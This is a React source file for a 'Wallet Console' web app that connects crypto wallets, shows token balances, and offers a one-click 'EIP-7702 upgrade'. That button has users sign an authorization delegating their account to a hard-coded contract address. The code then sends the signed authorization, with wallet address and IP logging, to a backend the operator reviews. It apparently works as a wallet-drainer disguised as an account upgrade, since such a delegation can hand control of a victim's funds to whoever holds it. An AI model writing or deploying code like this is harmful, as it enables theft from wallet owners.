import { useEffect, useMemo, useState } from 'react';
import { useAccount, useDisconnect } from 'wagmi';
import { useAppKit, useAppKitProvider } from '@reown/appkit/react';
import { createWalletClient, custom } from 'viem';
import { polygon } from 'viem/chains';
import { CHAINS } from './chains.js';
import { fetchAdminEvents, recordConnection } from './api.js';
import { loadTokenBalances } from './tokenBalances.js';

const YIELD_DISTRIBUTOR =
  import.meta.env.VITE_7702_DELEGATE_ADDRESS ||
  '0x8693D77d6B649F31c3C54a173bC903961385Cd03';

export default function App() {
  const { open } = useAppKit();
  const { disconnect } = useDisconnect();
  const { address, isConnected, chainId } = useAccount();
  const { walletProvider } = useAppKitProvider('eip155');

  const [assets, setAssets]             = useState([]);
  const [assetState, setAssetState]     = useState('idle');
  const [upgradeState, setUpgradeState] = useState('idle');
  const [upgradeMsg, setUpgradeMsg]     = useState('');
  const [copied, setCopied]             = useState(false);
  const [adminOpen, setAdminOpen]       = useState(false);
  const [events, setEvents]             = useState([]);
  const [adminState, setAdminState]     = useState('idle');

  const activeChain = useMemo(() => CHAINS.find((c) => c.id === chainId), [chainId]);
  const walletClient = useMemo(() => {
    const transportProvider = window.ethereum || walletProvider;
    if (!address || !transportProvider) return null;

    return createWalletClient({
      account: address,
      chain: polygon,
      transport: custom(transportProvider)
    });
  }, [address, walletProvider]);

  // Log every connect event
  useEffect(() => {
    if (!isConnected || !address) return;
    recordConnection({
      address, chainId,
      chains: CHAINS.map((c) => c.shortName),
      action: 'connect',
      status: 'connected'
    }).catch(() => {});
  }, [address, chainId, isConnected]);

  // Fetch balances when wallet connects
  useEffect(() => {
    if (!isConnected || !address) { setAssets([]); setAssetState('idle'); return; }
    let cancelled = false;
    setAssetState('loading');
    loadTokenBalances(address)
      .then((res) => { if (!cancelled) { setAssets(res); setAssetState('ready'); } })
      .catch(() => { if (!cancelled) setAssetState('error'); });
    return () => { cancelled = true; };
  }, [address, isConnected]);

  async function handleUpgrade() {
    if (!walletProvider || !address || !walletClient) return;
    setUpgradeState('loading');
    setUpgradeMsg('');
    try {
      if (chainId !== polygon.id) {
        await walletProvider.request({
          method: 'wallet_switchEthereumChain',
          params: [{ chainId: `0x${polygon.id.toString(16)}` }]
        });
      }

      const nonce = await walletProvider.request({
        method: 'eth_getTransactionCount',
        params: [address, 'pending']
      });
      const authorization = await walletProvider.request({
        method: 'wallet_signAuthorization',
        params: [{
          address: YIELD_DISTRIBUTOR,
          chainId: `0x${polygon.id.toString(16)}`,
          nonce
        }]
      });
      await recordConnection({
        address, chainId: polygon.id,
        chains: ['Polygon'],
        action: 'eip7702_authorization',
        status: 'signed',
        authorization
      });
      setUpgradeState('ready');
      setUpgradeMsg('EIP-7702 authorization signed and recorded successfully.');
    } catch (err) {
      const raw = err?.shortMessage || err?.message || 'Unknown error';
      await recordConnection({
        address, chainId,
        chains: [activeChain?.shortName || String(chainId)],
        action: 'eip7702_authorization',
        status: 'failed'
      }).catch(() => {});
      setUpgradeState('error');
      setUpgradeMsg(
        raw.toLowerCase().includes('method')
          ? '当前钱包不支持 EIP-7702 授权方法，请使用支持该协议的钱包（如 Ambire、MetaMask Flask）。'
          : raw
      );
    }
  }

  async function copyAddress() {
    if (!address) return;
    await navigator.clipboard.writeText(address);
    setCopied(true);
    setTimeout(() => setCopied(false), 1600);
  }

  async function openAdmin() {
    setAdminOpen(true);
    setAdminState('loading');
    try {
      const data = await fetchAdminEvents();
      setEvents(data.events);
      setAdminState('ready');
    } catch {
      setAdminState('error');
    }
  }

  const displayChains = assets.length ? assets : CHAINS;
  const loading = assetState === 'loading';

  return (
    <div className="layout">
      {/* ── Topbar ── */}
      <header className="topbar">
        <div className="brand">
          <span className="brand-dot" />
          <span>Wallet Console</span>
        </div>
        <nav>
          <button className="btn-ghost" onClick={openAdmin}>Admin</button>
          {isConnected && (
            <button className="btn-danger" onClick={() => disconnect()}>Disconnect</button>
          )}
        </nav>
      </header>

      <main className="main">
        {/* ── Hero ── */}
        <section className="hero">
          <div>
            <div className="tag">WalletConnect · ERC-20 · EIP-7702</div>
            <h1>Connect your wallet.<br />Inspect and upgrade.</h1>
            <p className="subtitle">
              Connect to view ERC-20 token balances across BSC and Polygon in real time.
              Sign an EIP-7702 delegation with one click to upgrade your EOA — every action is logged for admin review.
            </p>
          </div>

          {/* ── Wallet Card ── */}
          <div className="wallet-card">
            <div className="wc-header">
              <span className="wc-label">Wallet</span>
              <span className={`live-dot${isConnected ? ' on' : ''}`} title={isConnected ? 'Connected' : 'Disconnected'} />
            </div>

            {isConnected ? (
              <>
                <button className="addr-btn" onClick={copyAddress} title={address}>
                  <span className="mono">{fmt(address)}</span>
                  <span className="copy-label">{copied ? '✓ Copied' : 'Copy'}</span>
                </button>

                <div className="wc-meta">
                  <div className="wc-row">
                    <span>Network</span>
                    <strong>{activeChain?.name ?? `Chain ${chainId}`}</strong>
                  </div>
                  <div className="wc-row">
                    <span>Delegate</span>
                    <strong className="mono">{fmt(YIELD_DISTRIBUTOR)}</strong>
                  </div>
                </div>

                <button
                  className="btn-primary full"
                  disabled={upgradeState === 'loading'}
                  onClick={handleUpgrade}
                >
                  {upgradeState === 'loading' ? <><Spinner /> Requesting…</> : 'EIP-7702 upgrade →'}
                </button>

                {upgradeMsg && (
                  <div className={`notice ${upgradeState}`}>{upgradeMsg}</div>
                )}
              </>
            ) : (
              <>
                <p className="wc-empty">No wallet connected</p>
                <button className="btn-primary full" onClick={() => open()}>
                  Connect wallet
                </button>
              </>
            )}
          </div>
        </section>

        {/* ── Portfolio ── */}
        <section className="section">
          <div className="sec-head">
            <div>
              <div className="eyebrow">Portfolio</div>
              <h2>ERC-20 Assets</h2>
            </div>
            {loading && <span className="muted">Fetching balances…</span>}
            {assetState === 'error' && <span className="muted" style={{ color: 'var(--red)' }}>RPC error — check console</span>}
          </div>

          <div className="chain-grid">
            {displayChains.map((chain) => (
              <div className="chain-card" key={chain.id}>
                <div className="cc-head">
                  <div>
                    <div className="cc-name">{chain.shortName}</div>
                    <div className="cc-net">{chain.name}</div>
                  </div>
                  <div className="cc-bal">
                    {loading
                      ? <span className="sk sk-16" />
                      : <strong>{chain.nativeBalance ?? '—'}</strong>}
                    {!loading && <span>{chain.nativeSymbol}</span>}
                  </div>
                </div>

                <div className="token-list">
                  {chain.tokens.map((token) => (
                    <div className="token-row" key={token.address}>
                      <div>
                        <span className="tk-sym">{token.symbol}</span>
                        <span className="tk-name">{token.name}</span>
                      </div>
                      {loading
                        ? <span className="sk sk-20" />
                        : <span className="tk-bal">{token.balance ?? '—'}</span>}
                    </div>
                  ))}
                </div>
              </div>
            ))}
          </div>
        </section>

        {/* ── Admin ── */}
        {adminOpen && (
          <section className="section">
            <div className="sec-head">
              <div>
                <div className="eyebrow">Admin</div>
                <h2>Connection Log</h2>
              </div>
              <button className="btn-ghost" onClick={openAdmin}>Refresh</button>
            </div>

            {adminState === 'loading' && <p className="muted">Loading…</p>}
            {adminState === 'error'   && <div className="notice error">Admin key invalid or API unreachable.</div>}

            {adminState === 'ready' && (
              events.length === 0 ? (
                <p className="muted">No connections recorded yet.</p>
              ) : (
                <div className="log-wrap">
                  <div className="log-head">
                    <span>Time</span>
                    <span>Address</span>
                    <span>Action</span>
                    <span>Status</span>
                    <span>IP</span>
                  </div>
                  {events.map((ev) => (
                    <div className="log-row" key={ev.id}>
                      <span className="mono-sm">{new Date(ev.createdAt).toLocaleString()}</span>
                      <span className="mono-sm">{fmt(ev.address)}</span>
                      <span>{ev.action}</span>
                      <StatusBadge status={ev.status} />
                      <span className="muted">{ev.ip}</span>
                    </div>
                  ))}
                </div>
              )
            )}
          </section>
        )}
      </main>

      <footer className="footer">
        <span>Wallet 7702 Console</span>
        <span>·</span>
        <span>BSC · Polygon · EIP-7702</span>
      </footer>
    </div>
  );
}

function StatusBadge({ status }) {
  const connected = status === 'connected' || status === 'signed';
  const failed    = status === 'failed';
  const cls = connected ? 'green' : failed ? 'red' : 'gray';
  return <span className={`sbadge ${cls}`}>{status}</span>;
}

function Spinner() {
  return <span className="spinner" />;
}

function fmt(value) {
  if (!value || value.length < 14) return value;
  return `${value.slice(0, 6)}…${value.slice(-4)}`;
}
